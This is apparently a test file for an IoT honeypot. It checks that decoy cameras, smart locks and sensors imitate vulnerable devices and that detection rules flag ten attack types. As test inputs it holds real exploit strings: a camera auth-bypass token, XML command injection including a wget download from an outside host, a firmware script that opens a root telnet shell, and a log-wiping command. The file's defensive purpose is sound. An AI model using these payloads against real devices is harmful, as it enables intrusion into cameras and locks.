"""
HoneyBot-IoT — the ten device-specific attacks.

    CCTV camera     CAMERA_AUTH_BYPASS (CVE-2017-7921), CAMERA_CMD_INJECTION (CVE-2021-36260),
                    FIRMWARE_TAMPERING, CAMERA_SNAPSHOT_THEFT
    smart lock      LOCK_PIN_BRUTE, UNLOCK_REPLAY, LOCK_LOG_TAMPERING
    sensor          SENSOR_SPOOFING, ALARM_SUPPRESSION, SENSOR_FLOOD

First part: the honeypots answer like the real device and log the act (no database).
Second part: the detection rules turn those events into detections (PostgreSQL).
"""

import json
import os
import sys
import uuid

import pytest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from test_v07 import FakeSession, needs_db          # noqa: E402

DEVICE_TYPES = ["CAMERA_AUTH_BYPASS", "CAMERA_CMD_INJECTION", "FIRMWARE_TAMPERING", "CAMERA_SNAPSHOT_THEFT",
                "LOCK_PIN_BRUTE", "UNLOCK_REPLAY", "LOCK_LOG_TAMPERING",
                "SENSOR_SPOOFING", "ALARM_SUPPRESSION", "SENSOR_FLOOD"]


def _http(monkeypatch, app_name):
    pytest.importorskip("httpx")
    from fastapi.testclient import TestClient
    from http_honeypot import http_honeypot as h
    s = FakeSession(protocol="HTTP", device=app_name)
    s.auth = lambda u, p, ok, **kw: s.events.append(("auth", dict(kw, username=u, password=p, success=ok)))
    monkeypatch.setattr(h.SESSIONS, "get", lambda *a, **k: s)
    return h, s, TestClient(getattr(h, app_name))


BASIC = {"Authorization": "Basic YWRtaW46YWRtaW4="}          # admin:admin


# ── every type is mapped (MITRE, ML class, alert setting, report advice) ───────
def test_device_types_are_mapped_everywhere():
    from intel.mitre import TECHNIQUES_BY_TYPE, NAMES
    from ml.features import TYPE_TO_CLASS
    from ml.narrator import ADVICE
    import yaml
    cfg = yaml.safe_load(open(os.path.join(os.path.dirname(__file__), "..", "alerts", "alerts.yaml"), encoding="utf-8"))
    for t in DEVICE_TYPES:
        assert TECHNIQUES_BY_TYPE[t] and all(i in NAMES for i in TECHNIQUES_BY_TYPE[t]), t
        assert t in TYPE_TO_CLASS and t in ADVICE and t in cfg["types"], t


# ── CCTV ───────────────────────────────────────────────────────────────────────
def test_camera_auth_bypass(monkeypatch):
    h, s, c = _http(monkeypatch, "cctv")
    assert c.get("/Security/users").status_code == 401                     # no backdoor parameter
    r = c.get("/Security/users?auth=YWRtaW46MTEK")
    assert r.status_code == 200 and b"<userName>admin</userName>" in r.content
    r = c.get("/System/configurationFile?auth=YWRtaW46MTEK")
    assert r.status_code == 200 and len(r.content) > 1000
    ev = s.of("camera_auth_bypass")
    assert [e["path"] for e in ev] == ["/Security/users", "/System/configurationFile"]
    assert ev[0]["cve"] == "CVE-2017-7921"


def test_camera_command_injection_runs_in_the_fake_shell(monkeypatch):
    h, s, c = _http(monkeypatch, "cctv")
    body = '<?xml version="1.0"?><language>$(id>webLib/c)</language>'
    assert c.put("/SDK/webLanguage", content=body).status_code == 500        # what unpatched firmware returns
    assert s.of("camera_cmd_injection")[0]["command"] == "id"
    assert c.get("/c").text.startswith("uid=0(root)")                        # output written to the web root
    c.put("/SDK/webLanguage", content="<language>$(wget http://198.51.100.7/x.arm -O /tmp/x)</language>")
    assert [e["url"] for e in s.of("download_attempt")] == ["http://198.51.100.7/x.arm"]   # IOC, never fetched
    assert c.put("/SDK/webLanguage", content="<language>en</language>").status_code == 200


def test_firmware_upload_is_classified(monkeypatch):
    h, s, c = _http(monkeypatch, "cctv")
    c.post("/upgrade", files={"firmware": ("fw.bin", b"#!/bin/sh\ntelnetd -l /bin/sh\n")})
    c.post("/upgrade", files={"firmware": ("fw2.bin", b"\x7fELF" + b"\x00" * 60)})
    c.post("/upgrade", files={"firmware": ("fw3.bin", b"DH" + b"\x00" * 60)})
    assert [e["kind"] for e in s.of("firmware_upload")] == ["script", "elf", "vendor-image"]


def test_snapshot_access_is_logged(monkeypatch):
    h, s, c = _http(monkeypatch, "cctv")
    assert c.get("/cgi-bin/snapshot.cgi").status_code == 401
    for _ in range(3):
        assert c.get("/cgi-bin/snapshot.cgi?channel=2", headers=BASIC).status_code == 200
    assert len(s.of("snapshot_access")) == 3


# ── smart lock ─────────────────────────────────────────────────────────────────
def test_keypad_pin_brute_force(monkeypatch):
    h, s, c = _http(monkeypatch, "lock")
    from common.state import STATE
    STATE.set("smartlock", lock_state="locked", pin="1234")
    for pin in ("0000", "1111"):
        assert c.post("/api/v1/keypad", json={"pin": pin}).status_code == 403
    assert STATE.field("smartlock", "lock_state") == "locked"
    r = c.post("/api/v1/keypad", json={"pin": "1234"})
    assert r.status_code == 200 and r.json()["lock_state"] == "unlocked"
    assert [e["success"] for e in s.of("pin_attempt")] == [False, False, True]
    STATE.set("smartlock", lock_state="locked")


def test_lock_log_read_and_wipe(monkeypatch):
    h, s, c = _http(monkeypatch, "lock")
    from common.state import STATE
    tok = STATE.field("smartlock", "api_token")
    assert c.delete("/api/v1/logs").status_code == 401
    STATE.set("smartlock", actor="test", battery="80")
    assert c.get(f"/api/v1/logs?token={tok}").json()["entries"]
    r = c.delete(f"/api/v1/logs?token={tok}")
    assert r.status_code == 200 and STATE.changes("smartlock") == []
    assert s.of("log_tamper")[0]["via"] == "rest"


def test_lockctl_pin_and_log_clear():
    from common.fakeshell import FakeShell
    from common.state import STATE
    STATE.set("smartlock", lock_state="locked", pin="1234")
    s = FakeShell("smartlock", session=FakeSession())
    out, _ = s.run("lockctl unlock 9999")
    assert "wrong PIN" in out and STATE.field("smartlock", "lock_state") == "locked"
    s.run("lockctl unlock 1234")
    assert STATE.field("smartlock", "lock_state") == "unlocked"
    out, _ = s.run("lockctl log clear")
    assert "cleared" in out
    assert [e["success"] for e in s.session.of("pin_attempt")] == [False, True]
    assert s.session.of("log_tamper")
    STATE.set("smartlock", lock_state="locked")


def test_mqtt_unlock_with_pin():
    from mqtt_honeypot.mqtt_honeypot import apply_control
    from common.state import STATE
    STATE.set("smartlock", lock_state="locked", pin="1234")
    seen = []
    assert apply_control("lock/cmd", "unlock:0000", "203.0.113.5", on_pin=lambda p, ok: seen.append((p, ok))) is None
    assert apply_control("lock/cmd", '{"action":"unlock","pin":"1234"}', "203.0.113.5",
                         on_pin=lambda p, ok: seen.append((p, ok))) == {"lock_state": "unlocked"}
    assert seen == [("0000", False), ("1234", True)]
    assert apply_control("lock/cmd", "lock", "203.0.113.5") == {"lock_state": "locked"}    # no PIN: as before


# ── sensor ─────────────────────────────────────────────────────────────────────
def test_sensor_readings_can_be_spoofed_on_the_hmi(monkeypatch):
    h, s, c = _http(monkeypatch, "sensor")
    assert c.post("/api/readings", json={"temperature": "20"}).status_code == 401
    r = c.post("/api/readings", json={"temperature": "21.5", "alarm": "none", "evil": "x"}, headers=BASIC)
    assert r.status_code == 200 and r.json()["applied"] == {"temperature": "21.5", "alarm": "none"}
    assert json.loads(s.of("sensor_spoof")[0]["payload"]) == {"temperature": "21.5", "alarm": "none"}


def test_alarm_suppression_really_silences_the_alarm():
    from common.state import STATE
    STATE.set("sensor", temperature="24", pressure="101", humidity="60", temp_threshold="10", alarm_enabled="on")
    STATE.tick()
    assert STATE.field("sensor", "alarm") == "TEMP_HIGH"
    assert STATE.sensor_config("test", {"alarm_enabled": "off"}) == {"alarm_enabled": "off"}
    STATE.tick()
    assert STATE.field("sensor", "alarm") == "none"                      # breach no longer raised
    STATE.set("sensor", temp_threshold="80", alarm_enabled="on")


# ═══════════════════════════════════════════════════════════════════════════
#  Rules (PostgreSQL)
# ═══════════════════════════════════════════════════════════════════════════
def _ip():
    return f"198.20.{uuid.uuid4().int % 250}.{uuid.uuid4().int % 250}"


def _types(dets, ip):
    return {d["attack_type"]: d for d in dets if d["ip"] == ip}


@needs_db
def test_camera_rules():
    from common.db import Session, flush
    from intel import rules
    ip = _ip()
    s = Session("HTTP", "cctv", ip, 41000, 8080)
    s.event("camera_auth_bypass", payload="/System/configurationFile?auth=YWRtaW46MTEK",
            path="/System/configurationFile", cve="CVE-2017-7921")
    s.event("camera_cmd_injection", payload="id", command="id", cve="CVE-2021-36260")
    s.event("firmware_upload", payload="fw.bin (60 bytes, script)", kind="script", size=60)
    for _ in range(rules.SNAPSHOT_THRESHOLD):
        s.event("snapshot_access", payload="/cgi-bin/snapshot.cgi")
    s.close()
    flush(10)
    got = _types(rules.camera_attacks(), ip)
    assert got["CAMERA_AUTH_BYPASS"]["severity"] == "CRITICAL"          # config file = passwords stolen
    assert got["CAMERA_CMD_INJECTION"]["severity"] == "CRITICAL"
    assert got["FIRMWARE_TAMPERING"]["severity"] == "CRITICAL"          # a script, not a vendor image
    assert got["CAMERA_SNAPSHOT_THEFT"]["device"] == "cctv"


@needs_db
def test_lock_rules():
    from common.db import Session, flush
    from intel import rules
    ip = _ip()
    s = Session("HTTP", "smartlock", ip, 41001, 8081)
    for pin in ("0000", "1111", "2222", "3333", "4444"):
        s.event("pin_attempt", payload=pin, pin=pin, success=False)
    s.event("pin_attempt", payload="1234", pin="1234", success=True)
    s.event("log_tamper", payload="DELETE /api/v1/logs (4 entries)", entries=4)
    s.close()
    m = Session("MQTT", "smartlock", ip, 41002, 1883)
    m.event("mqtt_publish", payload="unlock", topic="lock/cmd", retain=True, via="mqtt")
    m.close()
    flush(10)
    got = _types(rules.lock_attacks(), ip)
    assert got["LOCK_PIN_BRUTE"]["severity"] == "CRITICAL"              # PIN found after guessing
    assert "retained" in got["UNLOCK_REPLAY"]["details"]
    assert got["LOCK_LOG_TAMPERING"]["device"] == "smartlock"


@needs_db
def test_repeated_unlocks_and_shell_log_wipe():
    from common.db import Session, flush
    from intel import rules
    ip = _ip()
    s = Session("SSH", "smartlock", ip, 41003, 2222)
    for _ in range(3):
        s.event("state_change", payload="lock_state=unlocked")
    s.command("rm -f /var/log/lock.log")
    s.close()
    flush(10)
    got = [d for d in rules.lock_attacks() if d["ip"] == ip]
    assert {d["attack_type"] for d in got} == {"UNLOCK_REPLAY", "LOCK_LOG_TAMPERING"}


@needs_db
def test_sensor_rules():
    from common.db import Session, flush
    from intel import rules
    ip = _ip()
    m = Session("MQTT", "sensor", ip, 41004, 1883)
    m.event("mqtt_publish", payload="23.1", topic="sensor/temperature")
    m.event("state_change", payload=json.dumps({"temp_threshold": "999"}))
    for _ in range(rules.FLOOD_THRESHOLD):
        m.event("mqtt_publish", payload="X", topic="sensor/telemetry")
    m.close()
    h = Session("HTTP", "sensor", ip, 41005, 8082)
    h.event("state_change", payload=json.dumps({"alarm_enabled": "off"}))
    h.close()
    flush(10)
    got = [d for d in rules.sensor_attacks() if d["ip"] == ip]
    types = {d["attack_type"] for d in got}
    assert types == {"SENSOR_SPOOFING", "ALARM_SUPPRESSION", "SENSOR_FLOOD"}
    why = " ".join(d["details"] for d in got if d["attack_type"] == "ALARM_SUPPRESSION")
    assert "999" in why and "switched off" in why


@needs_db
def test_harmless_device_use_raises_nothing():
    from common.db import Session, flush
    from intel import rules
    ip = _ip()
    s = Session("HTTP", "sensor", ip, 41006, 8082)
    s.event("state_change", payload=json.dumps({"temp_threshold": "75"}))       # a normal adjustment
    s.close()
    c = Session("HTTP", "cctv", ip, 41007, 8080)
    c.event("snapshot_access", payload="/cgi-bin/snapshot.cgi")                 # one picture
    c.close()
    flush(10)
    dets = rules.camera_attacks() + rules.lock_attacks() + rules.sensor_attacks()
    assert [d for d in dets if d["ip"] == ip] == []
